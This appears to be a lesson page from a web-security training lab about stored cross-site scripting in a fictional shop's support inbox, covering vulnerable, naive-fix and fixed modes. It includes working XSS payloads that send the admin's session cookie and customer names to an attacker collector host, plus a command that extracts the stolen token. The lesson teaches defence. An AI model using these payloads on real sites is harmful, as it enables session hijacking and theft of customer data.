---
id: xss-cookie-theft
category: A03
vulnerability: Cross-site scripting
title: A support message that steals the admin's session
target: shop
entry: support
modes: vulnerable, naive, fixed
order: 130
cwe: CWE-79
severity: 5
severity_reason: Steals the admin's session and takes the back office over
guide-1-field: message
guide-1-submit: default
guide-5-field: message
guide-5-submit: default
guide-7-field: message
guide-7-submit: default
guide-10-field: message
guide-10-submit: default
guide-1-why: The inbox writes a message into the admin's page unencoded. This one builds an `img` whose `onerror` requests the collector with `document.cookie` in the address: the admin's session, if a script can read it.
guide-2-why: The victim bot plays the shop's admin: it signs in and opens the Support inbox, and the message's `onerror` runs in the admin's browser.
guide-3-why: The collector logged the request with `nordvik_session=…` in it. `grep` takes the last one out of its log, and `use-cookie.py` stashes it for this lesson and mode.
guide-4-why: The attacker's page sets the stolen cookie in this browser and opens the back office: the shop greets us as the admin, and no password was typed.
guide-5-why: The naive fix marks the session cookie `HttpOnly`, so `document.cookie` no longer holds it. The same message still runs.
guide-6-why: The admin reads the inbox again. The collector gets the request, ending in an empty `c?`: the script ran, but found no cookie to read.
guide-7-why: The script runs in the admin's page, so `fetch('customers')` carries the admin's own cookie. It reads the Customers page and `sendBeacon` puts every customer name on it in the path of one request to the collector.
guide-8-why: The admin opens the inbox, and the message reads the back office as the admin.
guide-9-why: The collector's Callbacks page for Naive: one row whose path is the shop's customer list. `HttpOnly` hid the cookie, not the admin's session.
guide-10-why: Fixed encodes every message and sends `script-src 'self'`, so the tag is shown as text and no handler runs.
guide-11-why: The admin reads the inbox: the message is plain text, and nothing new reaches the collector.
guide-4-highlight: Welcome back, admin
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
source: shop/src/variants/xss-cookie-theft
summary-vulnerability: The Support inbox writes each message into the page as typed, and the admin's session cookie is readable by script.
summary-exploit: A message's `<img onerror>` sends the admin's `nordvik_session` to the collector; the attacker's page sets it and opens the back office as the admin.
summary-fix: Encode at output: the inbox escapes the message, so `<img …>` is text and no handler runs. `HttpOnly` and a strict CSP only limit the damage.
---

## What

Anyone can write to Nordvik's support: a topic, an order number and a message. The messages land in
the back office's **Support inbox**, and the shop's admin reads them there, signed in. The inbox writes
each message into the page exactly as it was typed, and the admin's session cookie can be read by
script.

So a message is a script that runs **in the admin's browser, as the admin**. Its first goal is the
session cookie: send it to the attacker, who puts it in their own requests and is signed in as the
admin, with no password. This is stored cross-site scripting used for **session hijacking**.

## Demo

The victim here is not you. The shop's admin is played by the **victim bot**: a headless browser in the
lab with its own cookies, which signs in as `admin` and opens the Support inbox when you press Run. The
Victim pane is the attacker, an ordinary visitor on the Contact support page.

**1. Vulnerable.** Write to support with this message (any topic, no order number). It sends
`document.cookie` to the attacker's collector, `{{collector}}`:

```victim
<img src=x onerror="new Image().src='//{{collector}}/c?'+document.cookie">
```

The shop thanks you for the message. Now the admin reads the inbox:

```victim-bot
admin-reads-support
```

The admin saw a message with a broken image and nothing else. The collector saw the request the
image's `onerror` made, with the admin's cookie in it: `GET /c?nordvik_session=…` on the collector's
[Loot page](http://{{collector}}/). Hand the session token from its log to the attacker's page:

```attacker-terminal
grep -o 'nordvik_session=[0-9a-f]*' ~/collector.log | tail -1 | /opt/tools/use-cookie.py xss-cookie-theft/vulnerable
```

The Victim pane is now the attacker's own browser. Open the page: it sets the stolen cookie and the
shop's back office greets you as the admin, with no password.

```attacker-web
phish/use-cookie-xss-cookie-theft
```

**2. Naive fix.** Switch to *Naive fix* (press `2`). The naive fix marks the session cookie `HttpOnly`,
so `document.cookie` no longer shows it. Post the same message and have the admin read it:

```victim
<img src=x onerror="new Image().src='//{{collector}}/c?'+document.cookie">
```

```victim-bot
admin-reads-support
```

The request still arrives on the [Loot page](http://{{collector}}/), so the script still ran, but it
ends in an empty `c?`: there was no cookie to read, and the session stolen in the first part is no use here (each mode has its own sessions). The
attacker does not need the cookie. The script runs in the admin's page, so every request it makes
carries the admin's cookie anyway. This message reads the back office's Customers page **as the admin**
and sends every customer's name on it to the collector, in the address of one request:

```victim
<img src=x onerror="fetch('customers').then(r=>r.text()).then(t=>navigator.sendBeacon('//{{collector}}/oob/naive/'+t.match(/[\w.]+(?=@nordvik)/g).join(',')))">
```

```victim-bot
admin-reads-support
```

Open the collector's Callbacks page for this mode:

```attacker-web
loot/oob
```

`/oob/naive/admin,erik.lund,anna.berg,…`: every customer of the shop, read by the admin's own browser.

**3. Fixed.** Switch to *Fixed* (press `3`). The Send and Run buttons act in the mode you are in now.
Post the first message again and have the admin read it:

```victim
<img src=x onerror="new Image().src='//{{collector}}/c?'+document.cookie">
```

```victim-bot
admin-reads-support
```

Nothing new reaches the collector: the [Loot page](http://{{collector}}/) still ends with the old lines. To see why, sign in as `admin`
(password `nordvik-admin-demo-only`) in the Victim pane and open the Support inbox: the messages,
including the ones posted in the other modes, show as text. Reset the shop to remove them.

## Why

`vulnerable.ts` writes a message into the inbox unencoded and hands out a cookie that scripts can read:

```ts
supportRouter(deps, (b) => new Safe(b), {
cookie: { httpOnly: false },
```

- `new Safe(b)` says "this is already markup". A support message is text from anyone on the internet,
  and it is shown to the most privileged user the shop has.
- `httpOnly: false` lets `document.cookie` read the session token. Once the token leaves the browser,
  the attacker is the admin until the session ends; the password never mattered.
- The naive fix keeps `(b) => new Safe(b)` and only sets `httpOnly: true`. That stops the cookie from
  being **read**. It does not stop the script from **running**, and a script in the page is the user:
  `fetch('customers')` is a same-origin request that carries the admin's cookie, and the response comes
  back to the script.
- The attacker never had to reach the back office. The admin's browser did the work.

## Fix

`fixed.ts` encodes the message, keeps the cookie `HttpOnly` and sends a strict policy:

```ts
supportRouter(deps, (b) => html`${b}`, {
cookie: { httpOnly: true },
csp: strictCsp(presenterOrigin),
```

- **Encode at output.** `` html`${b}` `` escapes the message, so `<img …>` is text in the inbox and no
  handler exists to run. This is the fix: the script never starts.
- **`HttpOnly` limits the damage, it does not stop the XSS.** It keeps the session token out of reach,
  which is worth having, but a script running in the page can still act as the user. Keep it on, and
  don't count it as the fix.
- **`SameSite` does not help here.** It stops other sites from sending the cookie; these requests come
  from the shop's own page, so they are same-site and carry it.
- **Defence in depth: a Content-Security-Policy.** `script-src 'self'` blocks inline handlers such as
  `onerror`, and `connect-src 'self'` and `img-src 'self'` stop a request to the collector, even if an
  output is missed some day.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- Stored XSS in an admin page is the worst kind: the attacker's text runs with the highest privileges
  the application has.
- Stealing the session cookie is only the easiest use of XSS. Without the cookie the script still acts
  as the user, from inside the page.
- `HttpOnly` stops the theft of the cookie, not the attack. `SameSite` stops cross-site requests, not
  same-site ones. Encoding the output stops the script.
- Encode every value where it is written, and back it up with a strict Content-Security-Policy.
- Weakness: [CWE-79: Improper Neutralization of Input During Web Page Generation](https://cwe.mitre.org/data/definitions/79.html).
- Further reading: the [OWASP Cross Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html).
